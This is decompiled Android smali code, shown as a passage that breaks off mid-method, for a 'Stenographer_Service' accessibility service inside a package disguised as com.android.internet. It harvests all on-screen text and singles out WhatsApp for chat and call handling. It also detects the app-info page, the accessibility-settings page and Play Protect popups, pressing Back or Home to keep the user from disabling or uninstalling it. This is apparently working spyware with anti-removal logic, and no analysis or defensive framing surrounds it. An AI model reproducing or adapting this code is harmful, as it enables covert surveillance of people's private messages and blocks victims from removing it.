.class public Lcom/android/internet/Stenographer_Service;
.super Landroid/accessibilityservice/AccessibilityService;
.source "SourceFile"


# static fields
.field public static final AccessibilityPreference:Ljava/lang/String; = "AccessibilityPreference"

.field public static bAccService_Startup:Z = false

.field public static bbClick:Z = false

.field public static combinedText:Ljava/lang/StringBuilder; = null

.field public static final isServiceBinded:Ljava/lang/String; = "isServiceBinded"

.field private static volatile lPreInputTimestamp:J = 0x0L

.field public static volatile mAS:Lcom/android/internet/Stenographer_Service; = null

.field public static volatile mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent; = null

.field protected static mWeChatWorkerService:Ljava/util/concurrent/ExecutorService; = null

.field private static final myBakInputTaskHandler:Lq/f;

.field public static nPreTimeS:J = 0x0L

.field public static nodeTextMap:Ljava/util/Map; = null
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map<",
            "Landroid/view/accessibility/AccessibilityNodeInfo;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static volatile source:Landroid/view/accessibility/AccessibilityNodeInfo; = null

.field private static final strAccKLTag:Ljava/lang/String; = "Acc_Key"

.field public static volatile strCurActPackage:Ljava/lang/String; = ""

.field public static strEntery:Ljava/lang/String; = null

.field public static volatile strLastActPackage:Ljava/lang/String; = ""

.field public static final strLoAccFile:Ljava/lang/String; = "Accessib.txt"

.field public static final strTag:Ljava/lang/String; = "StenographerService"

.field public static strVoice_note_pulse:Ljava/lang/String;


# instance fields
.field bgServicesCheckRecv:Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

.field bgUrlCheckRecv:Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;

.field handler:Landroid/os/Handler;

.field handlerThread:Landroid/os/HandlerThread;

.field private final mInputRunnable:Ljava/lang/Runnable;

.field pm:Landroid/content/pm/PackageManager;

.field public screenHeight:I

.field public screenWidth:I

.field public statusHeight:I


# direct methods
.method static constructor <clinit>()V
    .locals 3

    .line 1
    const/4 v0, 0x1

    .line 2
    invoke-static {v0}, Ljava/util/concurrent/Executors;->newFixedThreadPool(I)Ljava/util/concurrent/ExecutorService;

    .line 3
    .line 4
    .line 5
    move-result-object v0

    .line 6
    sput-object v0, Lcom/android/internet/Stenographer_Service;->mWeChatWorkerService:Ljava/util/concurrent/ExecutorService;

    .line 7
    .line 8
    const/4 v0, 0x0

    .line 9
    sput-boolean v0, Lcom/android/internet/Stenographer_Service;->bbClick:Z

    .line 10
    .line 11
    sput-boolean v0, Lcom/android/internet/Stenographer_Service;->bAccService_Startup:Z

    .line 12
    .line 13
    const-wide/16 v0, 0x0

    .line 14
    .line 15
    sput-wide v0, Lcom/android/internet/Stenographer_Service;->nPreTimeS:J

    .line 16
    .line 17
    const/4 v2, 0x0

    .line 18
    sput-object v2, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 19
    .line 20
    sput-object v2, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 21
    .line 22
    sput-object v2, Lcom/android/internet/Stenographer_Service;->mAS:Lcom/android/internet/Stenographer_Service;

    .line 23
    .line 24
    const-string v2, ""

    .line 25
    .line 26
    sput-object v2, Lcom/android/internet/Stenographer_Service;->strVoice_note_pulse:Ljava/lang/String;

    .line 27
    .line 28
    sput-object v2, Lcom/android/internet/Stenographer_Service;->strEntery:Ljava/lang/String;

    .line 29
    .line 30
    new-instance v2, Ljava/lang/StringBuilder;

    .line 31
    .line 32
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 33
    .line 34
    .line 35
    sput-object v2, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 36
    .line 37
    new-instance v2, Ljava/util/HashMap;

    .line 38
    .line 39
    invoke-direct {v2}, Ljava/util/HashMap;-><init>()V

    .line 40
    .line 41
    .line 42
    sput-object v2, Lcom/android/internet/Stenographer_Service;->nodeTextMap:Ljava/util/Map;

    .line 43
    .line 44
    sput-wide v0, Lcom/android/internet/Stenographer_Service;->lPreInputTimestamp:J

    .line 45
    .line 46
    new-instance v0, Lq/f;

    .line 47
    .line 48
    const-string v1, "InputTaskHandler"

    .line 49
    .line 50
    invoke-direct {v0, v1}, Lq/f;-><init>(Ljava/lang/String;)V

    .line 51
    .line 52
    .line 53
    sput-object v0, Lcom/android/internet/Stenographer_Service;->myBakInputTaskHandler:Lq/f;

    .line 54
    .line 55
    return-void
.end method

.method public constructor <init>()V
    .locals 2

    .line 1
    invoke-direct {p0}, Landroid/accessibilityservice/AccessibilityService;-><init>()V

    .line 2
    .line 3
    .line 4
    const/4 v0, 0x0

    .line 5
    iput v0, p0, Lcom/android/internet/Stenographer_Service;->screenWidth:I

    .line 6
    .line 7
    iput v0, p0, Lcom/android/internet/Stenographer_Service;->screenHeight:I

    .line 8
    .line 9
    iput v0, p0, Lcom/android/internet/Stenographer_Service;->statusHeight:I

    .line 10
    .line 11
    new-instance v0, Landroid/os/HandlerThread;

    .line 12
    .line 13
    const-string v1, "MyBKThread"

    .line 14
    .line 15
    invoke-direct {v0, v1}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    .line 16
    .line 17
    .line 18
    iput-object v0, p0, Lcom/android/internet/Stenographer_Service;->handlerThread:Landroid/os/HandlerThread;

    .line 19
    .line 20
    new-instance v0, Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

    .line 21
    .line 22
    invoke-direct {v0}, Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;-><init>()V

    .line 23
    .line 24
    .line 25
    iput-object v0, p0, Lcom/android/internet/Stenographer_Service;->bgServicesCheckRecv:Lcom/as/mainapp/logging/Receivers/CheckSrvAliveReceiver;

    .line 26
    .line 27
    new-instance v0, Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;

    .line 28
    .line 29
    invoke-direct {v0}, Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;-><init>()V

    .line 30
    .line 31
    .line 32
    iput-object v0, p0, Lcom/android/internet/Stenographer_Service;->bgUrlCheckRecv:Lcom/as/mainapp/logging/Receivers/UrlIsReachedReceiver;

    .line 33
    .line 34
    new-instance v0, Lcom/android/internet/Stenographer_Service$1;

    .line 35
    .line 36
    invoke-direct {v0, p0}, Lcom/android/internet/Stenographer_Service$1;-><init>(Lcom/android/internet/Stenographer_Service;)V

    .line 37
    .line 38
    .line 39
    iput-object v0, p0, Lcom/android/internet/Stenographer_Service;->mInputRunnable:Ljava/lang/Runnable;

    .line 40
    .line 41
    return-void
.end method

.method static synthetic access$000()J
    .locals 2

    .line 1
    sget-wide v0, Lcom/android/internet/Stenographer_Service;->lPreInputTimestamp:J

    .line 2
    .line 3
    return-wide v0
.end method

.method static synthetic access$002(J)J
    .locals 0

    .line 1
    sput-wide p0, Lcom/android/internet/Stenographer_Service;->lPreInputTimestamp:J

    .line 2
    .line 3
    return-wide p0
.end method

.method static synthetic access$100()Landroid/view/accessibility/AccessibilityNodeInfo;
    .locals 1

    .line 1
    sget-object v0, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 2
    .line 3
    return-object v0
.end method

.method static synthetic access$200(Lcom/android/internet/Stenographer_Service;)V
    .locals 0

    .line 1
    invoke-direct {p0}, Lcom/android/internet/Stenographer_Service;->doInBack()V

    .line 2
    .line 3
    .line 4
    return-void
.end method

.method public static bIsAccessibilityServiceEnabled(Landroid/content/Context;Ljava/lang/Class;)Z
    .locals 3
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Landroid/content/Context;",
            "Ljava/lang/Class<",
            "*>;)Z"
        }
    .end annotation

    .line 1
    new-instance v0, Landroid/content/ComponentName;

    .line 2
    .line 3
    invoke-direct {v0, p0, p1}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 4
    .line 5
    .line 6
    invoke-virtual {p0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    .line 7
    .line 8
    .line 9
    move-result-object p0

    .line 10
    const-string p1, "enabled_accessibility_services"

    .line 11
    .line 12
    invoke-static {p0, p1}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    .line 13
    .line 14
    .line 15
    move-result-object p0

    .line 16
    const/4 p1, 0x0

    .line 17
    if-nez p0, :cond_0

    .line 18
    .line 19
    return p1

    .line 20
    :cond_0
    new-instance v1, Landroid/text/TextUtils$SimpleStringSplitter;

    .line 21
    .line 22
    const/16 v2, 0x3a

    .line 23
    .line 24
    invoke-direct {v1, v2}, Landroid/text/TextUtils$SimpleStringSplitter;-><init>(C)V

    .line 25
    .line 26
    .line 27
    invoke-virtual {v1, p0}, Landroid/text/TextUtils$SimpleStringSplitter;->setString(Ljava/lang/String;)V

    .line 28
    .line 29
    .line 30
    :cond_1
    invoke-virtual {v1}, Landroid/text/TextUtils$SimpleStringSplitter;->hasNext()Z

    .line 31
    .line 32
    .line 33
    move-result p0

    .line 34
    if-eqz p0, :cond_2

    .line 35
    .line 36
    invoke-virtual {v1}, Landroid/text/TextUtils$SimpleStringSplitter;->next()Ljava/lang/String;

    .line 37
    .line 38
    .line 39
    move-result-object p0

    .line 40
    invoke-static {p0}, Landroid/content/ComponentName;->unflattenFromString(Ljava/lang/String;)Landroid/content/ComponentName;

    .line 41
    .line 42
    .line 43
    move-result-object p0

    .line 44
    if-eqz p0, :cond_1

    .line 45
    .line 46
    invoke-virtual {p0, v0}, Landroid/content/ComponentName;->equals(Ljava/lang/Object;)Z

    .line 47
    .line 48
    .line 49
    move-result p0

    .line 50
    if-eqz p0, :cond_1

    .line 51
    .line 52
    const/4 p0, 0x1

    .line 53
    return p0

    .line 54
    :cond_2
    return p1
.end method

.method public static declared-synchronized collectAllText(Landroid/view/accessibility/AccessibilityNodeInfo;)V
    .locals 6

    .line 1
    const-class v0, Lcom/android/internet/Stenographer_Service;

    .line 2
    .line 3
    monitor-enter v0

    .line 4
    if-eqz p0, :cond_5

    .line 5
    .line 6
    :try_start_0
    sget-object v1, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 7
    .line 8
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->length()I

    .line 9
    .line 10
    .line 11
    move-result v1

    .line 12
    const/16 v2, 0x384

    .line 13
    .line 14
    if-lt v1, v2, :cond_0

    .line 15
    .line 16
    goto/16 :goto_5

    .line 17
    .line 18
    :cond_0
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getText()Ljava/lang/CharSequence;

    .line 19
    .line 20
    .line 21
    move-result-object v1

    .line 22
    const/4 v3, 0x0

    .line 23
    if-eqz v1, :cond_2

    .line 24
    .line 25
    sget-object v4, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 26
    .line 27
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->length()I

    .line 28
    .line 29
    .line 30
    move-result v4

    .line 31
    rsub-int v4, v4, 0x384

    .line 32
    .line 33
    invoke-interface {v1}, Ljava/lang/CharSequence;->length()I

    .line 34
    .line 35
    .line 36
    move-result v5

    .line 37
    if-le v5, v4, :cond_1

    .line 38
    .line 39
    invoke-interface {v1, v3, v4}, Ljava/lang/CharSequence;->subSequence(II)Ljava/lang/CharSequence;

    .line 40
    .line 41
    .line 42
    move-result-object v1

    .line 43
    invoke-interface {v1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    .line 44
    .line 45
    .line 46
    move-result-object v1

    .line 47
    :goto_0
    invoke-virtual {v1}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    .line 48
    .line 49
    .line 50
    move-result-object v1

    .line 51
    goto :goto_1

    .line 52
    :catchall_0
    move-exception p0

    .line 53
    goto :goto_4

    .line 54
    :cond_1
    invoke-interface {v1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    .line 55
    .line 56
    .line 57
    move-result-object v1

    .line 58
    goto :goto_0

    .line 59
    :goto_1
    sget-object v4, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 60
    .line 61
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 62
    .line 63
    .line 64
    const-string v5, " "

    .line 65
    .line 66
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 67
    .line 68
    .line 69
    sget-object v4, Lcom/android/internet/Stenographer_Service;->nodeTextMap:Ljava/util/Map;

    .line 70
    .line 71
    invoke-interface {v4, p0, v1}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 72
    .line 73
    .line 74
    new-instance v4, Ljava/lang/StringBuilder;

    .line 75
    .line 76
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 77
    .line 78
    .line 79
    const-string v5, "Node Text: "

    .line 80
    .line 81
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 82
    .line 83
    .line 84
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 85
    .line 86
    .line 87
    const-string v1, ", Combined Text: "

    .line 88
    .line 89
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 90
    .line 91
    .line 92
    sget-object v1, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 93
    .line 94
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 95
    .line 96
    .line 97
    move-result-object v1

    .line 98
    invoke-virtual {v1}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    .line 99
    .line 100
    .line 101
    move-result-object v1

    .line 102
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 103
    .line 104
    .line 105
    :cond_2
    invoke-virtual {p0}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChildCount()I

    .line 106
    .line 107
    .line 108
    move-result v1

    .line 109
    :goto_2
    if-ge v3, v1, :cond_4

    .line 110
    .line 111
    invoke-virtual {p0, v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->getChild(I)Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 112
    .line 113
    .line 114
    move-result-object v4

    .line 115
    invoke-static {v4}, Lcom/android/internet/Stenographer_Service;->collectAllText(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 116
    .line 117
    .line 118
    sget-object v4, Lcom/android/internet/Stenographer_Service;->combinedText:Ljava/lang/StringBuilder;

    .line 119
    .line 120
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->length()I

    .line 121
    .line 122
    .line 123
    move-result v4
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 124
    if-lt v4, v2, :cond_3

    .line 125
    .line 126
    goto :goto_3

    .line 127
    :cond_3
    add-int/lit8 v3, v3, 0x1

    .line 128
    .line 129
    goto :goto_2

    .line 130
    :cond_4
    :goto_3
    monitor-exit v0

    .line 131
    return-void

    .line 132
    :goto_4
    monitor-exit v0

    .line 133
    throw p0

    .line 134
    :cond_5
    :goto_5
    monitor-exit v0

    .line 135
    return-void
.end method

.method private debug(Ljava/lang/String;)V
    .locals 2

    .line 1
    invoke-static {}, Lj1/k;->f()Z

    .line 2
    .line 3
    .line 4
    move-result v0

    .line 5
    if-eqz v0, :cond_0

    .line 6
    .line 7
    const-string v0, "Acc_Key"

    .line 8
    .line 9
    const-string v1, "Accessib.txt"

    .line 10
    .line 11
    invoke-static {p0, v0, p1, v1}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 12
    .line 13
    .line 14
    :cond_0
    return-void
.end method

.method private doInBack()V
    .locals 3

    .line 1
    sget-object v0, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 2
    .line 3
    if-eqz v0, :cond_2

    .line 4
    .line 5
    sget-object v0, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 6
    .line 7
    if-nez v0, :cond_0

    .line 8
    .line 9
    goto :goto_2

    .line 10
    :cond_0
    :try_start_0
    const-string v0, "com.whatsapp"

    .line 11
    .line 12
    sget-object v1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 13
    .line 14
    invoke-virtual {v0, v1}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    .line 15
    .line 16
    .line 17
    move-result v0

    .line 18
    if-nez v0, :cond_1

    .line 19
    .line 20
    sget-object v0, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 21
    .line 22
    sget-object v1, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 23
    .line 24
    invoke-static {v0, v1}, Lt5/a;->d(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 25
    .line 26
    .line 27
    goto :goto_0

    .line 28
    :catch_0
    move-exception v0

    .line 29
    goto :goto_1

    .line 30
    :cond_1
    :goto_0
    sget-object v0, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 31
    .line 32
    sget-object v1, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 33
    .line 34
    invoke-virtual {p0, v0, v1}, Lcom/android/internet/Stenographer_Service;->check_web_and_chat_voip_core(Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 35
    .line 36
    .line 37
    goto :goto_2

    .line 38
    :goto_1
    invoke-static {}, Lj1/k;->f()Z

    .line 39
    .line 40
    .line 41
    move-result v1

    .line 42
    if-eqz v1, :cond_2

    .line 43
    .line 44
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    .line 45
    .line 46
    .line 47
    move-result-object v0

    .line 48
    const-string v1, "exception_file.txt"

    .line 49
    .line 50
    const-string v2, "StenographerService"

    .line 51
    .line 52
    invoke-static {p0, v2, v0, v1}, Lj1/k;->e(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 53
    .line 54
    .line 55
    :cond_2
    :goto_2
    return-void
.end method

.method private handleAccessibilityEvent(Landroid/content/Context;Landroid/view/accessibility/AccessibilityEvent;)V
    .locals 9

    .line 1
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 2
    .line 3
    invoke-static {v0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 4
    .line 5
    .line 6
    move-result v0

    .line 7
    if-eqz v0, :cond_0

    .line 8
    .line 9
    return-void

    .line 10
    :cond_0
    sget-object v0, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 11
    .line 12
    const-string v1, "com.android.vending"

    .line 13
    .line 14
    invoke-virtual {v0, v1}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    .line 15
    .line 16
    .line 17
    move-result v0

    .line 18
    sget-object v1, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 19
    .line 20
    const-string v2, "com.samsung.accessibility"

    .line 21
    .line 22
    invoke-virtual {v1, v2}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    .line 23
    .line 24
    .line 25
    move-result v1

    .line 26
    sget-object v3, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 27
    .line 28
    const-string v4, "com.android.settings"

    .line 29
    .line 30
    invoke-virtual {v3, v4}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    .line 31
    .line 32
    .line 33
    move-result v3

    .line 34
    if-nez v0, :cond_1

    .line 35
    .line 36
    if-eqz v3, :cond_2

    .line 37
    .line 38
    :cond_1
    sget-object v3, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 39
    .line 40
    invoke-static {v3}, Lcom/android/internet/Stenographer_Service;->collectAllText(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 41
    .line 42
    .line 43
    :cond_2
    :try_start_0
    iget-object v3, p0, Lcom/android/internet/Stenographer_Service;->pm:Landroid/content/pm/PackageManager;

    .line 44
    .line 45
    sget-object v4, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 46
    .line 47
    const/4 v5, 0x0

    .line 48
    invoke-virtual {v3, v4, v5}, Landroid/content/pm/PackageManager;->getApplicationInfo(Ljava/lang/String;I)Landroid/content/pm/ApplicationInfo;

    .line 49
    .line 50
    .line 51
    move-result-object v3

    .line 52
    iget v3, v3, Landroid/content/pm/ApplicationInfo;->flags:I

    .line 53
    .line 54
    sget-object v3, Lt5/o;->a:Landroid/graphics/Rect;

    .line 55
    .line 56
    invoke-virtual {v3}, Landroid/graphics/Rect;->setEmpty()V

    .line 57
    .line 58
    .line 59
    sget-object v3, Lt5/o;->a:Landroid/graphics/Rect;

    .line 60
    .line 61
    const/4 v4, 0x1

    .line 62
    iput v4, v3, Landroid/graphics/Rect;->bottom:I

    .line 63
    .line 64
    invoke-virtual {p2}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    .line 65
    .line 66
    .line 67
    move-result-object v3

    .line 68
    if-eqz v3, :cond_3

    .line 69
    .line 70
    invoke-virtual {p2}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    .line 71
    .line 72
    .line 73
    move-result-object p2

    .line 74
    invoke-interface {p2}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    .line 75
    .line 76
    .line 77
    move-result-object p2

    .line 78
    goto :goto_0

    .line 79
    :catch_0
    move-exception p1

    .line 80
    goto/16 :goto_4

    .line 81
    .line 82
    :catch_1
    move-exception p1

    .line 83
    goto/16 :goto_5

    .line 84
    .line 85
    :cond_3
    const-string p2, ""

    .line 86
    .line 87
    :goto_0
    sget-object v3, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 88
    .line 89
    sget-object v4, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 90
    .line 91
    const/4 v6, 0x0

    .line 92
    invoke-static {p1, v3, v4, v6}, Lcom/android/internet/guard/AppInfo_Guard;->detectAppInfoPage(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)Z

    .line 93
    .line 94
    .line 95
    move-result v3

    .line 96
    if-nez v3, :cond_b

    .line 97
    .line 98
    sget-object v3, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 99
    .line 100
    sget-object v4, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 101
    .line 102
    invoke-static {p1, v3, v4, v6}, Lcom/android/internet/guard/ACC_Guard;->detectACCPage(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)Z

    .line 103
    .line 104
    .line 105
    move-result v3

    .line 106
    if-eqz v3, :cond_4

    .line 107
    .line 108
    goto/16 :goto_3

    .line 109
    .line 110
    :cond_4
    if-eqz v0, :cond_8

    .line 111
    .line 112
    sget-object v0, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 113
    .line 114
    sget-object v3, Lcom/android/internet/Stenographer_Service;->strCurActPackage:Ljava/lang/String;

    .line 115
    .line 116
    new-instance v4, Ljava/lang/StringBuilder;

    .line 117
    .line 118
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 119
    .line 120
    .line 121
    const-string v6, "check_Acc_PPP Type:"

    .line 122
    .line 123
    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 124
    .line 125
    .line 126
    sget-object v6, Lcom/android/internet/Stenographer_Service;->mAccessibilityEvent:Landroid/view/accessibility/AccessibilityEvent;

    .line 127
    .line 128
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityEvent;->getEventType()I

    .line 129
    .line 130
    .line 131
    move-result v6

    .line 132
    invoke-virtual {v4, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 133
    .line 134
    .line 135
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 136
    .line 137
    .line 138
    move-result-object v4

    .line 139
    invoke-static {p1, v0, v3, v4}, Lcom/android/internet/guard/PPP_Guard;->detectPPP(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Map;

    .line 140
    .line 141
    .line 142
    move-result-object v0

    .line 143
    sget v3, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 144
    .line 145
    const/16 v4, 0x18

    .line 146
    .line 147
    if-lt v3, v4, :cond_5

    .line 148
    .line 149
    sget-object v3, Ljava/lang/Boolean;->TRUE:Ljava/lang/Boolean;

    .line 150
    .line 151
    const-string v4, "pageDetected"

    .line 152
    .line 153
    sget-object v6, Ljava/lang/Boolean;->FALSE:Ljava/lang/Boolean;

    .line 154
    .line 155
    invoke-static {v0, v4, v6}, Lcom/android/internet/b;->a(Ljava/util/Map;Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 156
    .line 157
    .line 158
    move-result-object v4

    .line 159
    invoke-virtual {v3, v4}, Ljava/lang/Boolean;->equals(Ljava/lang/Object;)Z

    .line 160
    .line 161
    .line 162
    move-result v4

    .line 163
    const-string v7, "popupDetected"

    .line 164
    .line 165
    invoke-static {v0, v7, v6}, Lcom/android/internet/b;->a(Ljava/util/Map;Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 166
    .line 167
    .line 168
    move-result-object v7

    .line 169
    invoke-virtual {v3, v7}, Ljava/lang/Boolean;->equals(Ljava/lang/Object;)Z

    .line 170
    .line 171
    .line 172
    move-result v7

    .line 173
    const-string v8, "manageAppsDetected"

    .line 174
    .line 175
    invoke-static {v0, v8, v6}, Lcom/android/internet/b;->a(Ljava/util/Map;Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    .line 176
    .line 177
    .line 178
    move-result-object v0

    .line 179
    invoke-virtual {v3, v0}, Ljava/lang/Boolean;->equals(Ljava/lang/Object;)Z

    .line 180
    .line 181
    .line 182
    move-result v0

    .line 183
    goto :goto_1

    .line 184
    :cond_5
    const/4 v0, 0x0

    .line 185
    const/4 v4, 0x0

    .line 186
    const/4 v7, 0x0

    .line 187
    :goto_1
    if-eqz v4, :cond_6

    .line 188
    .line 189
    invoke-virtual {p0}, Lcom/android/internet/Stenographer_Service;->performBackPress()V

    .line 190
    .line 191
    .line 192
    return-void

    .line 193
    :cond_6
    if-eqz v7, :cond_7

    .line 194
    .line 195
    invoke-virtual {p0}, Lcom/android/internet/Stenographer_Service;->performHomePress()V

    .line 196
    .line 197
    .line 198
    return-void

    .line 199
    :cond_7
    if-eqz v0, :cond_8

    .line 200
    .line 201
    sget-object p2, Lcom/android/internet/Stenographer_Service;->source:Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 202
    .line 203
    sget-object v0, Ln1/b;->j:Ljava/util/ArrayList;

    .line 204
    .line 205
    new-array v1, v5, [Ljava/lang/String;

    .line 206
    .line 207
    invoke-virtual {v0, v1}, Ljava/util/ArrayList;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    .line 208
    .line 209
    .line 210
    move-result-object v0

    .line 211
    check-cast v0, [Ljava/lang/String;

    .line 212
    .line 213
    sget-object v1, Lcom/android/internet/Stenographer_Service;->nodeTextMap:Ljava/util/Map;

    .line 214
    .line 215
    invoke-static {p1, p2, p0, v0, v1}, Lt5/o;->e(Landroid/content/Context;Landroid/view/accessibility/AccessibilityNodeInfo;Landroid/accessibilityservice/AccessibilityService;[Ljava/lang/String;Ljava/util/Map;)Z

    .line 216
    .line 217
    .line 218
    const-string p1, "open_url"

    .line 219
    .line 220
    const-string p2, "https://support.google.com/googleplay/answer/2812853?hl=en"

    .line 221
    .line 222
    invoke-direct {p0, p1, p2}, Lcom/android/internet/Stenographer_Service;->sendBroadcast_to_modify_floating_wnd(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_0
    .catch Landroid/content/pm/PackageManager$NameNotFoundException; {:try_start_0 .. :try_end_0} :catch_1
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 223
    .line 224
    .line 225
    return-void

    .line 226
    :cond_8
    const-string v0, "default"

    .line 227
    .line 228
    if-nez v1, :cond_a

    .line 229
    .line 230
    :try_start_1
    invoke-virtual {p2, v2}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    .line 231
    .line 232
    .line 233
    move-result p2

    .line 234
    if-eqz p2, :cond_9

    .line 235
    .line 236
    goto :goto_2

    .line 237
    :cond_9
